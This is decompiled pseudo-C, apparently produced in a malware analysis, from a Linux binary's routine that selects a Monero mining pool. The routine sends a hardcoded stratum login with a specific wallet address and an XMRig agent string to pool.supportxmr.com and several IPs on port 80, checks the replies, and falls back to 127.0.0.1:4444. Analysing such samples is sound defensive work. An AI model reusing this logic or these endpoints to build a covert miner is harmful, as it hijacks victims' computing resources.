/*
 * chooseServer1: login stratum, verifica risposta, scelta del pool
 * Estratto da decompiled/5c96cf20bbbd5084_chooseServer1_x64.c (Ghidra 11.4.3), senza libc.
 */

// ---------------------------------------------------------
// Function: FUN_004002a2 @ 004002a2
// ---------------------------------------------------------

undefined8 FUN_004002a2(long param_1,ulong param_2)

{
  undefined8 uVar1;
  ulong uVar2;
  long lVar3;
  char *local_38 [5];
  uint local_c;
  
  if (param_2 < 10) {
    uVar1 = 0;
  }
  else {
    uVar2 = FUN_00405330(param_1);
    if (uVar2 == param_2) {
      if (*(char *)(param_1 + (param_2 - 1)) == '\n') {
        local_38[0] = "\"jsonrpc\":";
        local_38[1] = "\"id\":1";
        local_38[2] = "\"status\":\"OK\"";
        local_38[3] = "\"algo\":\"rx/0\"";
        for (local_c = 0; local_c < 4; local_c = local_c + 1) {
          lVar3 = FUN_00405810(param_1,local_38[(int)local_c]);
          if (lVar3 == 0) {
            return 0;
          }
        }
        uVar1 = 1;
      }
      else {
        uVar1 = 0;
      }
    }
    else {
      uVar1 = 0;
    }
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_0040035a @ 0040035a
// ---------------------------------------------------------

undefined8 FUN_0040035a(undefined8 param_1,undefined8 param_2)

{
  ulong *puVar1;
  char cVar2;
  int iVar3;
  int *piVar4;
  long lVar5;
  ulong local_958 [16];
  undefined1 local_8d8 [2056];
  undefined4 local_d0;
  int local_cc;
  undefined8 local_c8;
  undefined8 local_c0;
  long local_b0;
  undefined1 local_a8 [4];
  undefined4 local_a4;
  undefined4 local_a0;
  undefined4 local_9c;
  ulong local_78;
  long local_70;
  ulong local_68;
  int local_5c;
  long local_58;
  ulong local_50;
  char *local_48;
  int local_3c;
  long local_38;
  ulong local_30;
  ulong local_28;
  ulong *local_20;
  int local_14;
  long local_10;
  
  FUN_00405985(local_a8,0,0x30);
  local_a4 = 0;
  local_a0 = 1;
  local_9c = 6;
  FUN_00405b5b(10);
  local_3c = FUN_00400d5b(param_1,param_2,local_a8,&local_b0);
  FUN_00405b5b(0);
  if (local_3c == 0) {
    local_48 = 
    "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":{\"login\":\"48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD\",\"pass\":\"x\",\"agent\":\"XMRig/5.4.0 (Linux x86_64) libuv/1.43.0 gcc/11.2.0\",\"algo\":[\"rx/0\"]}}\n"
    ;
    local_50 = FUN_00405330(
                           "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":{\"login\":\"48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD\",\"pass\":\"x\",\"agent\":\"XMRig/5.4.0 (Linux x86_64) libuv/1.43.0 gcc/11.2.0\",\"algo\":[\"rx/0\"]}}\n"
                           );
    for (local_10 = local_b0; local_10 != 0; local_10 = *(long *)(local_10 + 0x28)) {
      if ((*(int *)(local_10 + 4) == 2) || (*(int *)(local_10 + 4) == 10)) {
        if (*(int *)(local_10 + 4) == 2) {
          local_58 = *(long *)(local_10 + 0x18) + 4;
        }
        else {
          local_58 = *(long *)(local_10 + 0x18) + 8;
        }
        local_5c = FUN_004029ec(*(undefined4 *)(local_10 + 4),*(undefined4 *)(local_10 + 8),
                                *(undefined4 *)(local_10 + 0xc));
        if (local_5c != -1) {
          iVar3 = FUN_00400bcf(local_5c,3,0);
          local_68 = (ulong)iVar3;
          if (-1 < (long)local_68) {
            FUN_00400bcf(local_5c,4,local_68 | 0x800);
          }
          iVar3 = FUN_00400d28(local_5c,*(undefined8 *)(local_10 + 0x18),
                               *(undefined4 *)(local_10 + 0x10));
          if (iVar3 != 0) {
            piVar4 = (int *)FUN_00400b9f();
            if (*piVar4 != 0x73) {
              FUN_00405b9b(local_5c);
              goto LAB_0040083b;
            }
            local_c8 = 10;
            local_c0 = 0;
            local_20 = local_958;
            for (local_14 = 0x10; puVar1 = local_20, local_14 != 0; local_14 = local_14 + -1) {
              local_20 = local_20 + 1;
              *puVar1 = 0;
            }
            local_958[(ulong)(long)local_5c >> 6] =
                 local_958[(ulong)(long)local_5c >> 6] | 1L << ((byte)local_5c & 0x3f);
            local_3c = FUN_00402ba1(local_5c + 1,0,local_958,0,&local_c8);
            if (local_3c < 0) {
              FUN_00400294();
            }
            else if (local_3c == 0) {
              FUN_00405b9b(local_5c);
              goto LAB_0040083b;
            }
            if ((local_958[(ulong)(long)local_5c >> 6] >> ((byte)local_5c & 0x3f) & 1) == 0) {
              FUN_00400294();
            }
            else {
              local_cc = -1;
              local_d0 = 4;
              iVar3 = FUN_00400fd5(local_5c,1,4,&local_cc,&local_d0);
              if (iVar3 < 0) {
                FUN_00400294();
              }
              if (local_cc != 0) {
                FUN_00405b9b(local_5c);
                goto LAB_0040083b;
              }
            }
          }
          FUN_00400bcf(local_5c,4,local_68);
          local_c8 = 10;
          local_c0 = 0;
          FUN_004029c5(local_5c,1,0x15,&local_c8,0x10);
          local_c8 = 10;
          local_c0 = 0;
          FUN_004029c5(local_5c,1,0x14,&local_c8,0x10);
          local_28 = 0;
          while ((local_28 < local_50 &&
                 (local_70 = FUN_00402989(local_5c,local_48 + local_28,local_50 - local_28,0),
                 -1 < local_70))) {
            local_28 = local_28 + local_70;
          }
          if (local_28 == local_50) {
            FUN_00405985(local_8d8,0,0x800);
            local_78 = 0x7f8;
            local_30 = 0;
            do {
              if (((local_78 <= local_30) ||
                  (local_38 = FUN_00401e61(local_5c,local_8d8 + local_30,local_78 - local_30,0),
                  local_38 < 0)) || (local_38 == 0)) break;
              local_30 = local_30 + local_38;
              lVar5 = FUN_00405200(local_8d8,10);
            } while (lVar5 == 0);
            FUN_00405b9b(local_5c);
            if ((-1 < local_38) && (cVar2 = FUN_004002a2(local_8d8,local_30), cVar2 != '\0')) {
              thunk_FUN_004077b0(local_b0);
              return 1;
            }
          }
          else {
            FUN_00405b9b(local_5c);
          }
        }
      }
LAB_0040083b:
    }
    thunk_FUN_004077b0(local_b0);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00400868 @ 00400868
// ---------------------------------------------------------

undefined8 FUN_00400868(undefined8 param_1,undefined8 param_2)

{
  char cVar1;
  undefined8 uVar2;
  uint local_14 [2];
  int local_c;
  
  local_c = FUN_00402abe();
  if (local_c == -1) {
    FUN_00402f6d("fork failed:");
    FUN_00400130(2);
  }
  if (local_c == 0) {
    cVar1 = FUN_0040035a(param_1,param_2);
    if (cVar1 != '\0') {
      FUN_00400130(0);
    }
    FUN_00400130(2);
  }
  FUN_00402b39(local_14);
  if (((local_14[0] & 0x7f) == 0) && (((int)local_14[0] >> 8 & 0xffU) == 0)) {
    uVar2 = 1;
  }
  else {
    uVar2 = 0;
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_004008ff @ 004008ff
// ---------------------------------------------------------

undefined8 FUN_004008ff(void)

{
  char cVar1;
  char *local_58 [9];
  uint local_c;
  
  local_58[0] = "pool.supportxmr.com";
  local_58[1] = "80";
  local_58[2] = "141.94.96.195";
  local_58[3] = "80";
  local_58[4] = "141.94.96.71";
  local_58[5] = "80";
  local_58[6] = "141.94.96.144";
  local_58[7] = "80";
  local_c = 0;
  while( true ) {
    if (3 < local_c) {
      FUN_00403102("127.0.0.1:4444");
      return 0;
    }
    cVar1 = FUN_00400868(local_58[(long)(int)local_c * 2],local_58[(long)(int)local_c * 2 + 1]);
    if (cVar1 != '\0') break;
    local_c = local_c + 1;
  }
  FUN_00403064("%s:%s\n",local_58[(long)(int)local_c * 2],local_58[(long)(int)local_c * 2 + 1]);
  return 0;
}
